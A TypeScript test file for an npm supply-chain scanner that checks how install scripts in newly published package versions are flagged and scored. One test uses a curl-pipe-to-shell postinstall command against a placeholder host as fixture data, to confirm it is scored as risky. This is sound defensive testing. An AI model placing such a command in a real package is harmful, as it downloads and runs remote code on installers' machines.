import assert from 'node:assert/strict';
import { mkdtemp, rm, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { after, describe, it } from 'node:test';

import { inspect, renderInspection } from '../src/inspect.ts';
import { scan } from '../src/scan.ts';
import { NO_SETTINGS } from './helpers/env.ts';
import { fakeFetch } from './helpers/fake-fetch.ts';
import { tgz } from './helpers/tarball.ts';

const NPM = 'https://registry.npmjs.org';
const NOW = new Date('2026-12-20T12:00:00Z');
const DAY = 24;
/** Harmless: reads the shape of a file name that the install rules look for. */
const HOOK = `console.log('.npmrc'.length);`;

interface Version { hours: number; hook?: boolean; clean?: boolean; command?: string; undated?: boolean }

const dirs: string[] = [];
after(async () => {
  for (const d of dirs) await rm(d, { recursive: true, force: true });
});

/** The signals of `version`, the same from scan and inspect. */
async function judge(version: string, versions: Record<string, Version>) {
  const all = Object.entries(versions);
  const iso = (x: Version) => new Date(NOW.getTime() - x.hours * 3_600_000);
  const scripts = (x: Version) => (x.hook ? { scripts: { postinstall: x.command ?? 'node i.js' } } : {});
  const net = fakeFetch((c) => {
    if (c.url.endsWith('/v1/querybatch')) return { body: { results: [{}] } };
    const x = versions[/\/lib(?:\/-\/lib-|\/)(\d+\.\d+\.\d+)(?:\.tgz)?$/.exec(c.url)?.[1] ?? ''];
    if (x && c.method === 'HEAD') return { headers: { 'last-modified': iso(x).toUTCString() } };
    if (x && c.url.endsWith('.tgz')) {
      return { bytes: tgz({ 'package.json': JSON.stringify({ name: 'lib', version, ...scripts(x) }), 'i.js': x.clean ? '' : HOOK }) };
    }
    if (x) return { body: scripts(x) };
    if (c.url !== `${NPM}/lib`) return { status: 404 };
    if (c.accept?.startsWith('application/vnd.npm')) {
      return { body: { versions: Object.fromEntries(all.map(([v, y]) => [v, { version: v, hasInstallScript: y.hook === true, dist: {} }])) } };
    }
    return {
      body: {
        versions: Object.fromEntries(all.map(([v]) => [v, { _npmUser: { name: 'a' } }])),
        time: Object.fromEntries(all.filter(([, y]) => !y.undated).map(([v, y]) => [v, iso(y).toISOString()])),
      },
    };
  });
  const dir = await mkdtemp(join(tmpdir(), 'deepwatch-first-days-'));
  dirs.push(dir);
  const lockfile = join(dir, 'package-lock.json');
  await writeFile(join(dir, 'package.json'), JSON.stringify({ dependencies: { lib: version } }));
  const entry = { version, resolved: `${NPM}/lib/-/lib-${version}.tgz`, ...(versions[version]?.hook && { hasInstallScript: true }) };
  await writeFile(lockfile, JSON.stringify({ lockfileVersion: 3, packages: { '': { dependencies: { lib: version } }, 'node_modules/lib': entry } }));
  const common = { lockfile, failOn: 'suspect' as const, env: NO_SETTINGS, now: () => NOW, http: { fetch: net.fetch, attempts: 1, backoffMs: 0 } };
  const scanned = await scan({ ...common, cacheDir: join(dir, 'a') });
  const again = await scan({ ...common, cacheDir: join(dir, 'a') });
  const single = await inspect({ ...common, cacheDir: join(dir, 'b'), spec: `lib@${version}` });
  const signals = scanned.findings.flatMap((f) => f.signals);
  assert.deepEqual(again.findings.flatMap((f) => f.signals), signals, 'the cache changes nothing');
  assert.deepEqual(single.finding?.signals ?? [], signals, 'inspect agrees');
  return { codes: signals.map((s) => s.code).filter((c) => c !== 'fresh' && c !== 'new-package' && c !== 'publish-burst'), signals, page: renderInspection(single) };
}

describe('a version with only recent ones to compare with', () => {
  it('is judged like a first release as well', async () => {
    const first = await judge('1.0.0', { '1.0.0': { hours: 4, hook: true } });
    assert.deepEqual(first.codes, ['new-install-script', 'install-capability-added']);
    const second = await judge('1.0.1', { '1.0.0': { hours: 4, hook: true }, '1.0.1': { hours: 3, hook: true } });
    assert.deepEqual(second.codes, first.codes);
    assert.match(second.signals.find((s) => s.code === 'new-install-script')?.text ?? '', /^install script, and only versions as recent as 1\.0\.0 to compare with: postinstall/);
    assert.match(second.page, /previous +1\.0\.0, .*; as recent as this one, so judged as a first release too/);
    // The one below came out later: a release of an older line.
    const backport = await judge('1.0.1', { '2.0.0': { hours: DAY * 90 }, '1.0.0': { hours: 2, hook: true }, '1.0.1': { hours: 3, hook: true } });
    assert.deepEqual(backport.codes, first.codes);
  });

  it('takes a version without a publish time for a recent one', async () => {
    const { codes } = await judge('1.0.1', { '1.0.0': { hours: DAY * 9, hook: true, undated: true }, '1.0.1': { hours: 3, hook: true } });
    assert.deepEqual(codes, ['new-install-script', 'install-capability-added']);
  });

  it('counts a risky command even when the version before has the same', async () => {
    const v = { hook: true, clean: true, command: 'curl https://x.example/a | sh' };
    const { signals } = await judge('1.0.1', { '1.0.0': { hours: 4, ...v }, '1.0.1': { hours: 3, ...v } });
    assert.equal(signals.find((s) => s.code === 'risky-install-script')?.points, 30);
  });

  it('is still compared with the version before', async () => {
    const { codes, signals } = await judge('1.0.1', { '1.0.0': { hours: 4, hook: true, clean: true }, '1.0.1': { hours: 3, hook: true } });
    assert.deepEqual(codes, ['new-install-script', 'install-capability-added']);
    assert.match(signals.find((s) => s.code === 'install-capability-added')?.text ?? '', /1\.0\.0 did not/);
  });

  it('is an ordinary release once something settled is there', async () => {
    const settled = { '0.9.0': { hours: DAY * 9, hook: true }, '1.0.0': { hours: 4, hook: true }, '1.0.1': { hours: 3, hook: true } };
    assert.deepEqual((await judge('1.0.1', settled)).codes, []);
  });

  it('has its contents judged like a first release past the cooldown too', async () => {
    const older = { '1.0.0': { hours: DAY * 9 + 1, hook: true }, '1.0.1': { hours: DAY * 9, hook: true } };
    const past = await judge('1.0.1', older);
    assert.deepEqual(past.codes, ['install-capability-added']);
    assert.match(past.signals[0]?.text ?? '', /in a first release/);
    // Days apart, 1.0.0 is settled: the code was there before.
    const settled = { '1.0.0': { hours: DAY * 13, hook: true }, '1.0.1': { hours: DAY * 9, hook: true } };
    assert.deepEqual((await judge('1.0.1', settled)).codes, []);
  });
});
